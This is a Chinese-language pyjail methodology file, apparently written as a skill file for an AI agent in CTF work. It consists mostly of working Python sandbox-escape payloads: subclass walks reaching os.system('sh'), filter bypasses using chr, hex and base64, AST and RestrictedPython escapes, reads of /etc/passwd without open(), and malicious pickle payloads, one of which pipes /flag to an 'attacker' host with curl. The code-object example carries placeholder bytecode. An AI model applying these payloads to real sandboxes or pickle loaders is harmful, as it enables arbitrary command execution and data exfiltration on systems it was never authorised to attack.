# Python 沙箱逃逸（Pyjail）——完整方法论

> **AI 加载指令**：加载本文件以获取完整的 pyjail 逃逸技术。涵盖通过子类遍历恢复 `__builtins__`、通过 `getattr`/`chr()` 绕过关键字、基于 AST 的沙箱绕过、RestrictedPython 逃逸、使用自定义 globals 的 exec、无需 `open()` 的文件读取、pickle 反序列化以及 code object 操作。假定已加载 [SKILL.md](./SKILL.md) 以识别沙箱类型。

---

## 1. 通过子类遍历恢复 __builtins__

基本技术：遍历 Python 的类层次结构以找到有用的类。

### 调用链

```python
# Start from any object literal
().__class__                          # <class 'tuple'>
().__class__.__bases__                # (<class 'object'>,)
().__class__.__bases__[0]             # <class 'object'>
().__class__.__bases__[0].__subclasses__()  # ALL loaded classes

# Find useful subclass (index varies by Python version):
# Look for: os._wrap_close, warnings.catch_warnings, subprocess.Popen
# Example: find os._wrap_close
for i, cls in enumerate(''.__class__.__bases__[0].__subclasses__()):
    if 'wrap_close' in str(cls):
        print(i, cls)
        break

# Access os.system via __init__.__globals__
().__class__.__bases__[0].__subclasses__()[INDEX].__init__.__globals__['system']('sh')
```

### 常见的有用子类

| 类 | 访问方式 | 用途 |
|---|---|---|
| `os._wrap_close` | `.__init__.__globals__['system']` | 命令执行 |
| `warnings.catch_warnings` | `.__init__.__globals__['__builtins__']['__import__']` | 恢复 `__import__` |
| `subprocess.Popen` | 直接：`Popen(['sh'], ...)` | 命令执行 |
| `importlib._bootstrap._ModuleLock` | `.__init__.__globals__` | 访问导入机制 |
| `codecs.IncrementalDecoder` | `.__init__.__globals__` | 另一个 globals 访问点 |

### 替代起点

```python
''.__class__.__mro__[1].__subclasses__()   # from string
[].__class__.__mro__[1].__subclasses__()   # from list
{}.__class__.__mro__[1].__subclasses__()   # from dict
(0).__class__.__mro__[1].__subclasses__()  # from int
True.__class__.__mro__[1].__subclasses__() # from bool
```

---

## 2. 关键字绕过技术

### 当 import/os/system 被过滤时

```python
# String concatenation
__builtins__.__dict__['__imp'+'ort__']('o'+'s').system('sh')

# getattr
getattr(__builtins__, '__import__')('os').system('sh')
getattr(getattr(__builtins__, '__impo' + 'rt__')('o' + 's'), 'system')('sh')

# chr() construction
eval(chr(95)*2 + chr(105) + chr(109) + chr(112) + chr(111) + chr(114) + chr(116) + chr(95)*2)
# Builds "__import__"

# Hex escape in string
eval("\x5f\x5f\x69\x6d\x70\x6f\x72\x74\x5f\x5f('os').system('sh')")

# Unicode escape
eval("\u005f\u005f\u0069\u006d\u0070\u006f\u0072\u0074\u005f\u005f('os')")

# Base64
import base64
eval(base64.b64decode('X19pbXBvcnRfXygnb3MnKS5zeXN0ZW0oJ3NoJyk='))
```

### 当引号被过滤时

```python
# Use chr() to build strings without quotes
s = chr(115) + chr(104)  # "sh"
__import__(chr(111)+chr(115)).system(s)

# Use bytes/bytearray
eval(bytes([111, 115]).decode())  # "os"

# Use input() in Python 2 (reads from stdin)
# Use dict keys: list({1:2})[0].__class__.__name__  etc.
```

### 当点号被过滤时

```python
# Use getattr
getattr(getattr(__builtins__, '__import__')('os'), 'system')('sh')

# Use __getattribute__
''.__class__.__getattribute__(''.__class__, '__bases__')
```

### 当括号被过滤时

```python
# Python 2: print is a statement
# Python 3: decorators, class definitions, or __init_subclass__
@exec
@input
class X:
    pass
# Prompts for input, evaluates as Python code

# Using __init_subclass__
class Exploit:
    def __init_subclass__(cls, **kwargs):
        __import__('os').system('sh')

class Trigger(Exploit):
    pass
```

---

## 3. 基于 AST 的沙箱绕过

某些沙箱会解析 AST 并阻止危险节点。

### 常见 AST 限制及绕过方式

| 被阻止的 AST 节点 | 绕过方式 |
|---|---|
| `ast.Import` / `ast.ImportFrom` | 改用 `__import__()` 调用 |
| `ast.Call` | 使用装饰器、`__init_subclass__` 或类实例化副作用 |
| `ast.Attribute`（点号访问） | 使用 `getattr()` 或 `__getattribute__` |
| `ast.Subscript`（`[]`） | 使用 `__getitem__` 方法 |
| 所有表达式 | 使用 format 字符串：`f"{__import__('os').system('sh')}"` |

### 绕过调用限制

```python
# If ast.Call is blocked but ast.FunctionDef is allowed:
class X:
    __class_getitem__ = staticmethod(exec)
X['__import__("os").system("sh")']  # Subscript triggers exec

# Or via __init_subclass__
class Base:
    def __init_subclass__(cls, cmd='', **kwargs):
        __import__('os').system(cmd)
class Evil(Base, cmd='sh'):
    pass
```

---

## 4. RESTRICTEDPYTHON 绕过

RestrictedPython 用于 Plone/Zope 及部分 CTF。

### 关键限制与逃逸

| 限制 | 绕过方式 |
|---|---|
| 禁止 `_` 前缀属性 | 使用 `getattr` 配合计算得到的字符串 |
| 禁止 `__import__` | 遍历 `__subclasses__` 寻找导入机制 |
| `_getattr_` 包装器 | 寻找不经过 `_getattr_` 的代码路径 |
| `_getiter_` 包装器 | 使用 `map`/`filter` 代替直接迭代 |

```python
# RestrictedPython typically instruments attribute access with _getattr_
# Bypass by accessing __globals__ through method __func__
[x for x in ().__class__.__bases__[0].__subclasses__()
 if 'BuiltinImporter' in str(x)][0].load_module('os').system('sh')
```

---

## 5. 不使用 open() 读取文件

```python
# help() function leaks file contents
help.__class__.__init__.__globals__  # access globals

# license() / credits() in interactive mode
# They use open() internally

# pathlib
from pathlib import Path
Path('/etc/passwd').read_text()

# os module
import os
os.read(os.open('/etc/passwd', os.O_RDONLY), 1000)

# codecs
import codecs
codecs.open('/etc/passwd').read()

# URL handlers
import urllib.request
urllib.request.urlopen('file:///etc/passwd').read()

# linecache
import linecache
linecache.getlines('/etc/passwd')
```

---

## 6. PICKLE 反序列化逃逸

如果沙箱对不可信数据使用 `pickle.loads()`：

```python
import pickle
import os

class Exploit(object):
    def __reduce__(self):
        return (os.system, ('sh',))

# Serialize
payload = pickle.dumps(Exploit())

# Raw pickle opcodes (no Python class needed):
# cos\nsystem\n(S'sh'\ntR.
payload = b"cos\nsystem\n(S'sh'\ntR."
pickle.loads(payload)  # executes os.system('sh')
```

### 高级 Pickle Gadget

```python
# Multi-stage: read file + send over network
payload = b"""(S'curl http://attacker/?flag='
ios
system
(S'cat /flag | curl -d @- http://attacker/'
tR."""

# Using __import__ in pickle:
# c__builtin__\n__import__\n(S'os'\ntRp0\n(S'system'\ng0\ntR
```

---

## 7. CODE OBJECT 操作

构造一个 Python code object 以绕过对 `exec`/`eval` 的限制。

```python
import types

# Build code object that calls os.system
code = types.CodeType(
    0,                   # argcount
    0,                   # posonlyargcount (Python 3.8+)
    0,                   # kwonlyargcount
    2,                   # nlocals
    4,                   # stacksize
    0,                   # flags
    b'\x97\x00...',      # bytecode (platform-specific)
    (None,),             # constants
    ('__import__', 'os', 'system', 'sh'),  # names
    (),                  # varnames
    'exploit',           # filename
    'exploit',           # name
    1,                   # firstlineno
    b'',                 # lnotab
)
exec(code)
```

### 更简单的方法：编译 + 修改

```python
# Compile allowed code, modify bytecode to do something else
c = compile("pass", "<x>", "exec")
# Replace co_code, co_consts, co_names in the code object
# Then exec(modified_code)
```

---

## 8. PYTHON 2 与 PYTHON 3 的区别

| 方面 | Python 2 | Python 3 |
|---|---|---|
| `input()` | 求值表达式（危险） | 读取字符串（安全） |
| `exec` | 语句：`exec "code"` | 函数：`exec("code")` |
| 字符串类型 | `str` (bytes) + `unicode` | `str` (unicode) + `bytes` |
| `file()` 内置函数 | 存在：`file('/etc/passwd').read()` | 已移除 |
| 除法 | 默认整数除法 | 浮点除法 |
| `__builtins__` | 模块或 dict（取决于上下文） | 模块或 dict |

---

## 9. CTF PYJAIL 快速检查清单

```
1. What Python version? (2 vs 3, exact minor)
2. What's available in __builtins__?
3. Is eval/exec available?
4. Is __import__ available?
5. Are underscores (_) allowed?
6. Are dots (.) allowed?
7. Are parentheses allowed?
8. Are quotes (' ") allowed?
9. Character length limit?
10. Newline allowed? (multi-statement)
11. Is output returned to you?
12. What modules are pre-imported?
13. Is the jail forking or threading?
14. Any AST-level restrictions?
15. Is pickle/marshal/shelve used anywhere?
```

---

## 10. 决策树

```
Python sandbox escape
├── __builtins__ intact?
│   ├── YES → __import__('os').system('sh')
│   └── NO → need to recover builtins
├── Can access __class__/__bases__/__subclasses__?
│   ├── YES → subclass walk to find os/subprocess
│   └── NO (underscores blocked)
│       ├── getattr available? → getattr((), chr(95)*2 + 'class' + chr(95)*2)
│       └── Everything blocked? → try decorators, f-strings, code objects
├── Keywords filtered?
│   ├── String concat: 'im'+'port'
│   ├── chr(): chr(105)+chr(109)+...
│   ├── Hex: "\x69\x6d\x70\x6f\x72\x74"
│   └── getattr + computed string
├── eval/exec available?
│   ├── YES → construct payload string + eval/exec
│   └── NO → class tricks (__init_subclass__, __class_getitem__)
├── Pickle/marshal in scope?
│   └── YES → craft malicious pickle → os.system via __reduce__
└── Need file read only (no exec)?
    ├── pathlib.Path.read_text()
    ├── os.read(os.open(...))
    └── linecache.getlines()
```
